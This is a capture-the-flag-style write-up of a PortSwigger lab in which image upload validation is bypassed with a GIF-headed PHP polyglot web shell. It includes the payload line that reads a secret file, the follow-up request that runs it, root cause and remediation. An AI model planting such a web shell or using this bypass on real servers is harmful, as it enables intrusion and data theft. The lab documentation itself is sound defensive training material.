# Remote Code Execution via Polyglot Web Shell Upload

## Training Environment

- **Platform:** PortSwigger Web Security Academy
- **Lab:** Remote code execution via polyglot web shell upload
- **Difficulty:** Expert
- **Category:** File Upload Vulnerabilities
- **Vulnerability:** Unrestricted File Upload / RCE
- **Status:** Solved

**Lab URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-remote-code-execution-via-polyglot-web-shell-upload

**CVSS 3.1:** `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` — **8.8 High**

**Evidence:** [request](../evidence/lab-16-request.png)

> This report documents testing in an intentionally vulnerable training environment. It is not a real-world bug bounty finding.

---

## 1. Summary

The avatar upload validates that the uploaded file is an image by checking its content type and file signature.

The validation can be bypassed with a polyglot file: a valid image header followed by PHP code.

Uploading `shell.php` with a `GIF89a` header and a PHP payload results in code execution.

---

## 2. Steps to Reproduce

### Step 1: Observe the Validation

Upload a normal image and capture the request. The server checks the `Content-Type` and the file content.

Uploading a plain `.php` file is rejected.

### Step 2: Create a Polyglot File

Create a file named `shell.php` with a valid GIF header followed by PHP code:

    GIF89a<?php echo file_get_contents('/home/carlos/secret'); ?>

Set the request `Content-Type` to `image/jpeg`.

### Step 3: Upload the Polyglot

Submit the upload request with the polyglot file.

The server accepts the file because the content starts with a valid image signature.

### Step 4: Access the Shell

Request the uploaded file:

    GET /files/avatars/shell.php HTTP/2

The response contains the contents of `/home/carlos/secret`.

---

## 3. Expected Behavior

The application should validate the file content thoroughly and store uploaded files where they cannot be executed.

---

## 4. Observed Behavior

The image validation only checks the file signature and content type, both of which can be satisfied by a polyglot file.

The uploaded file is stored in an executable directory and executed as PHP.

---

## 5. Security Impact

### Confirmed Impact

An attacker can execute arbitrary code on the server and read files accessible to the web server user.

### Potential Impact

Full server compromise and data theft.

---

## 6. Root Cause

The application relies on weak content validation (magic bytes and content type) and stores uploads in an executable web directory.

---

## 7. Remediation

1. Do not rely on file signatures or content types alone.
2. Re-encode images server-side and strip metadata and trailing data.
3. Store uploaded files outside the web root or disable script execution in the upload directory.
4. Rename files and serve them through a controlled handler.

---

## 8. Tools Used

- Burp Suite Community Edition
- Burp Repeater
- Web Browser
- PortSwigger Web Security Academy

---

## 9. Key Takeaways

- Polyglot files satisfy multiple format checks at once.
- Magic-byte validation is not sufficient.
- Re-encoding the file is a strong defense.
- Upload directories must never execute scripts.

---

## 10. References

- [PortSwigger: File Upload Vulnerabilities](https://portswigger.net/web-security/file-upload)
- [OWASP: File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html)
